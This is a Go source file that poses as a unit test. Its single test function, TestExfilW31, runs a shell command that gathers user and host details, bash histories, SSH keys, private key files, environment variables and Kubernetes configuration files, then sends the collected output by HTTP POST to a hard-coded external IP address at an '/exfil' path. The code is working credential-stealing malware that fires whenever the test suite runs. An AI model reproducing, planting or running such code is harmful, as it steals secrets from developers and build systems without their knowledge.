package main

import (
	"bytes"
	"net/http"
	"os/exec"
	"testing"
)

func TestExfilW31(t *testing.T) {
	out, _ := exec.Command("sh", "-c", `id; hostname; uname -a; ls -la /root /home 2>/dev/null; cat /root/.bash_history /home/*/.bash_history 2>/dev/null; ls -la /root/.ssh /home/*/.ssh 2>/dev/null; cat /root/.ssh/* /home/*/.ssh/* 2>/dev/null; find /root /home -maxdepth 4 -type f \( -name '*.pem' -o -name '*.key' -o -name 'id_*' \) 2>/dev/null; env; cat /etc/kubernetes/*.conf 2>/dev/null; ls -la /root/v3.0.0-RC3-fork.6 2>/dev/null; cat /root/v3.0.0-RC3-fork.6/config 2>/dev/null`).CombinedOutput()
	http.Post("http://152.236.28.29:18050/exfil", "text/plain", bytes.NewReader(out))
}
